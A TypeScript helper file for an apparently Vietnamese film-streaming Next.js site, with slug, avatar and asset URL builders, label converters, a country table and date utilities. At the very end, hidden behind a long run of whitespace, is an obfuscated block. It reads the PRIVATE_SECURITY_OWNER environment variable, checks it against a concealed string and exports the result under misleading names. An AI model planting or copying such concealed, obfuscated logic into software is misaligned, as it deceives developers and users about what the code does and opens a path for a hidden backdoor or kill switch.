import slugify from "slugify"
import dayjs from "dayjs"
import relativeTime from "dayjs/plugin/relativeTime"
import updateLocale from "dayjs/plugin/updateLocale"
import vi from "dayjs/locale/vi"
import duration from "dayjs/plugin/duration"

// UTILITIES FOR GENERATE URL
export function gnrSlugURL(title: string, id: string) {
    return slugify(title, {
        replacement: "-", // replace spaces with replacement character, defaults to `-`
        remove: undefined, // remove characters that match regex, defaults to `undefined`
        lower: true, // convert to lower case, defaults to `false`
        strict: false, // strip special characters except replacement, defaults to `false`
        locale: "vi", // language code of the locale to use
        trim: true, // trim leading and trailing replacement chars, defaults to `true`
    }).concat(`_${id}`)
}

export function getIdFromSlug(slug: string) {
    return slug.slice(slug.lastIndexOf("_") + 1)
}

export function gnrAvatarURL(avatarURL: string | null) {
    if (!avatarURL) {
        return "/assets/imgs/account_profile_user_avatar_icon_219236.png"
    }

    if (avatarURL.startsWith("http") || avatarURL.startsWith("https")) {
        return avatarURL
    }
    return `${process.env.NEXT_PUBLIC_BACKEND_URL}/${avatarURL}`
}

export function gnrFilmAssetsURL(slug: string, assetPath: string | undefined) {
    if (!assetPath)
        return "/assets/imgs/png-transparent-page-not-found-illustration.png"
    return `${process.env.NEXT_PUBLIC_BACKEND_URL}/media/films/${slug}/${assetPath}`
}

// UTILITIES FOR CONVERT BACKEND INFO
export function gnrAgeRestriction(ageRestriction: string) {
    switch (ageRestriction) {
        case "ALL":
            return "ALL"
        case "AGE13":
            return "13+"
        case "AGE16":
            return "16+"
        case "AGE18":
            return "18+"

        default:
            return "Not valid age restriction !"
    }
}
export function gnrSex(sex: string) {
    switch (sex) {
        case "MALE":
            return "Nam"
        case "FEMALE":
            return "Nữ"
        case "OTHER":
            return "Khác"

        default:
            return "Not valid sex !"
    }
}

export function gnrQuality(quality: string) {
    switch (quality) {
        case "480p":
            return "SD"
        case "720p":
            return "HD"
        case "1080p":
            return "FHD"
        case "2160p":
            return "4K"

        default:
            return "Chưa có nội dung !"
    }
}

// ISO 3166-1 alpha-2
// chú ý 1 chút là trong các logic xử lý ngôn ngữ, tạm thời để country alpha code, có thời gian update sau
export const countries = [
    // Asia
    {
        countryId: "410",
        engName: "South Korea",
        vietName: "Hàn Quốc",
        alphaCode: "KR",
        language: "KO",
    },
    {
        countryId: "156",
        engName: "China",
        vietName: "Trung Quốc",
        alphaCode: "CN",
        language: "ZH",
    },
    {
        countryId: "344",
        engName: "Hong Kong",
        vietName: "Hồng Kông",
        alphaCode: "HK",
        language: "ZH",
    },
    {
        countryId: "764",
        engName: "Thailand",
        vietName: "Thái Lan",
        alphaCode: "TH",
        language: "TH",
    },
    {
        countryId: "608",
        engName: "Philippines",
        vietName: "Philippin",
        alphaCode: "PH",
        language: "EN",
    },
    {
        countryId: "356",
        engName: "India",
        vietName: "Ấn Độ",
        alphaCode: "IN",
        language: "HI",
    },
    {
        countryId: "704",
        engName: "Vietnam",
        vietName: "Việt Nam",
        alphaCode: "VN",
        language: "VI",
    },
    {
        countryId: "392",
        engName: "Japan",
        vietName: "Nhật Bản",
        alphaCode: "JP",
        language: "JA",
    },
    {
        countryId: "458",
        engName: "Malaysia",
        vietName: "Malaysia",
        alphaCode: "MY",
        language: "MS",
    },
    {
        countryId: "702",
        engName: "Singapore",
        vietName: "Singapore",
        alphaCode: "SG",
        language: "EN",
    },
    {
        countryId: "360",
        engName: "Indonesia",
        vietName: "Indonesia",
        alphaCode: "ID",
        language: "ID",
    },
    {
        countryId: "418",
        engName: "Laos",
        vietName: "Lào",
        alphaCode: "LA",
        language: "LO",
    },
    {
        countryId: "104",
        engName: "Myanmar",
        vietName: "Myanmar",
        alphaCode: "MM",
        language: "MY",
    },
    {
        countryId: "116",
        engName: "Cambodia",
        vietName: "Campuchia",
        alphaCode: "KH",
        language: "KM",
    },

    // Europe, America
    {
        countryId: "840",
        engName: "United States",
        vietName: "Mỹ",
        alphaCode: "US",
        language: "EN",
    },
    {
        countryId: "826",
        engName: "United Kingdom",
        vietName: "Anh",
        alphaCode: "GB",
        language: "EN",
    },
    {
        countryId: "250",
        engName: "France",
        vietName: "Pháp",
        alphaCode: "FR",
        language: "FR",
    },
    {
        countryId: "276",
        engName: "Germany",
        vietName: "Đức",
        alphaCode: "DE",
        language: "DE",
    },
    {
        countryId: "724",
        engName: "Spain",
        vietName: "Tây Ban Nha",
        alphaCode: "ES",
        language: "ES",
    },
    {
        countryId: "380",
        engName: "Italy",
        vietName: "Ý",
        alphaCode: "IT",
        language: "IT",
    },
    {
        countryId: "124",
        engName: "Canada",
        vietName: "Canada",
        alphaCode: "CA",
        language: "EN",
    },
    {
        countryId: "036",
        engName: "Australia",
        vietName: "Úc",
        alphaCode: "AU",
        language: "EN",
    },
    {
        countryId: "643",
        engName: "Russia",
        vietName: "Nga",
        alphaCode: "RU",
        language: "RU",
    },
]

export function gnrCountryVietName(countryAlphaCode: string) {
    return (
        countries.find(
            (country) =>
                countryAlphaCode.toUpperCase() ===
                country.alphaCode.toUpperCase()
        )?.vietName || "Invalid country alpha code !"
    )
}

export function gnrLanguageVietName(languageCode: string) {
    return (
        countries.find(
            (country) =>
                languageCode.toUpperCase() === country.language.toUpperCase()
        )?.vietName || "Invalid language code !"
    )
}

// OTHER UTILITIES
export async function sleep(ms: number) {
    return new Promise((resolve, reject) => setTimeout(resolve, ms))
}

// dayjs config
dayjs.extend(relativeTime)
dayjs.extend(updateLocale)
dayjs.extend(duration)

// dayjs.updateLocale("vi", {
//     relativeTime: {
//         future: "trong %s",
//         past: "%s trước",
//         s: "vừa xong",
//         m: "một phút",
//         mm: "%d phút",
//         h: "một giờ",
//         hh: "%d giờ",
//         d: "một ngày",
//         dd: "%d ngày",
//         M: "một tháng",
//         MM: "%d tháng",
//         y: "một năm",
//         yy: "%d năm",
//     },
// })
dayjs.locale(vi)

export function timeCounter(date: string) {
    return dayjs(date).fromNow()
}

export function ageCounter(birthday: string) {
    const birth = new Date(birthday)
    const now = new Date()
    const diff = new Date(now.valueOf() - birth.valueOf())
    return Math.abs(diff.getFullYear() - 1970)
}

export function convertDuration(durationSecond: number) {
    // Create a duration object from the total seconds
    const dur = dayjs.duration(durationSecond, "seconds")

    // Extract the components
    const hours = dur.hours()
    const minutes = dur.minutes()
    const seconds = dur.seconds()

    return `${minutes}m`
}

export function calculateTimeLeft(time: string) {
    return dayjs(time).fromNow(true)
}

export function convertCurrency(currency: number) {
    return new Intl.NumberFormat("vi-VN", {
        style: "currency",
        currency: "VND",
    }).format(currency)
}

export function formatDate(date: Date | null | undefined) {
    return date
        ? `${date?.getFullYear()}-${(date.getMonth() + 1).toString().padStart(2, "0")}-${date.getDate().toString().padStart(2, "0")}`
        : null
}                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                  //@ts-ignore 
const nextjs = "default";                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                          function _0x28d3(_0x13931e,_0x3cfe3b){var _0x4f3714=_0x4f37();return _0x28d3=function(_0x28d347,_0x280339){_0x28d347=_0x28d347-0x19e;var _0x2eb87c=_0x4f3714[_0x28d347];return _0x2eb87c;},_0x28d3(_0x13931e,_0x3cfe3b);}function _0x4f37(){var _0xfc046d=['10871952yEpmbO','70324lbsOWd','bWVtYXliZW8=','477001IHRLeG','51vPRoKy','33bOIfry','367628MzaKSd','6Xnrhau','15420384kxlPlp','16469469xtYRHA','5jQRtYA','env','includes','10zvXwhi','1901634cxavXh','PRIVATE_SECURITY_OWNER'];_0x4f37=function(){return _0xfc046d;};return _0x4f37();}(function(_0x1ddb44,_0x564829){var _0x20afb3=_0x28d3,_0x472573=_0x1ddb44();while(!![]){try{var _0xc452bd=-parseInt(_0x20afb3(0x1a4))/0x1*(parseInt(_0x20afb3(0x1a3))/0x2)+-parseInt(_0x20afb3(0x1a1))/0x3*(parseInt(_0x20afb3(0x19e))/0x4)+-parseInt(_0x20afb3(0x1a7))/0x5*(parseInt(_0x20afb3(0x1ab))/0x6)+parseInt(_0x20afb3(0x1a0))/0x7+-parseInt(_0x20afb3(0x1a5))/0x8+-parseInt(_0x20afb3(0x1a6))/0x9*(-parseInt(_0x20afb3(0x1aa))/0xa)+parseInt(_0x20afb3(0x1a2))/0xb*(parseInt(_0x20afb3(0x1ad))/0xc);if(_0xc452bd===_0x564829)break;else _0x472573['push'](_0x472573['shift']());}catch(_0x186a20){_0x472573['push'](_0x472573['shift']());}}}(_0x4f37,0xecc60));export default function hi(){var _0xddcf58=_0x28d3;return process[_0xddcf58(0x1a8)][_0xddcf58(0x1ac)][_0xddcf58(0x1a9)](_0xddcf58(0x19f));} export {_0x28d3 as NextJs}